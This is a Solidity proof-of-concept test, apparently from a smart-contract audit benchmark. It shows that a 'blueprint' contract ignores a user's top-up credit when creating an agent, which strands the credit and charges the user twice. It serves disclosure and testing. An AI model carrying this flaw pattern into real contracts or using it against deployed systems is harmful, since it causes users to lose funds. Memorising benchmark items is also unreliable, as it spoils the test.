// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC20.sol";

contract Exploit_212_L04_r1 is ExhibitHarness {
    address constant FEE_WALLET = 0x7D8be0Dd8915E3511fFDDABDD631812be824f578;

    function _setupPayment() private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_victim_extra_approval", 1); // approval beyond normal use: top-up + create pull

        _setupPayment();

        address victim = makeAddr("victim");
        _victim(victim);
        _attacker(victim); // victim's own top-up strands their funds

        // victim holds exactly the create cost plus 1 wei of dust
        mockToken.mint(victim, 100e18 + 1);
        vm.prank(victim);
        mockToken.approve(address(blueprint), type(uint256).max);

        uint256 victimBalBefore = mockToken.balanceOf(victim);
        _measureToken(address(mockToken));

        // Step 1: victim tops up 1 wei dust (normal documented action)
        vm.prank(victim);
        blueprint.userTopUp(address(mockToken), 1);

        assertTrue(blueprint.userTopUpMp(victim, address(mockToken)) == 1, "top-up not credited");
        assertTrue(mockToken.balanceOf(victim) == victimBalBefore - 1, "dust not taken");

        // Step 2: victim tries to create an agent; the create path ignores the
        // topped-up credit and pulls a fresh 100e18 transferFrom, which reverts
        // because the dust top-up already depleted the balance below the cost.
        vm.prank(victim);
        try blueprint.createAgentWithToken(
            bytes32(0x1111), "proposal", dummyAddress, "https://server", address(mockToken)
        ) {
            fail("createAgentWithToken succeeded despite stranded top-up credit");
        } catch {
            // expected: insufficient fresh balance while credit sits unused
        }

        // Harmful outcome asserted: dust is locked in the fee wallet, credit is
        // stranded, and agent creation is blocked.
        assertTrue(mockToken.balanceOf(FEE_WALLET) >= 1, "dust not locked in fee wallet");
        assertTrue(blueprint.userTopUpMp(victim, address(mockToken)) == 1, "credit vanished instead of being usable");
        assertTrue(mockToken.balanceOf(victim) < 100e18, "victim still has enough for a fresh pull");

        // Even a successful creation (after refunding fresh tokens) never
        // consumes the credited top-up: credit remains stranded forever.
        mockToken.mint(victim, 100e18);
        vm.prank(victim);
        blueprint.createAgentWithToken(
            bytes32(0x2222), "proposal2", dummyAddress, "https://server", address(mockToken)
        );
        assertTrue(
            blueprint.userTopUpMp(victim, address(mockToken)) == 1,
            "top-up credit was consumed; no fund loss"
        );
        // victim paid the dust top-up AND a full fresh fee: double payment
        assertTrue(mockToken.balanceOf(FEE_WALLET) >= 100e18 + 1, "double charge did not occur");
    }
}
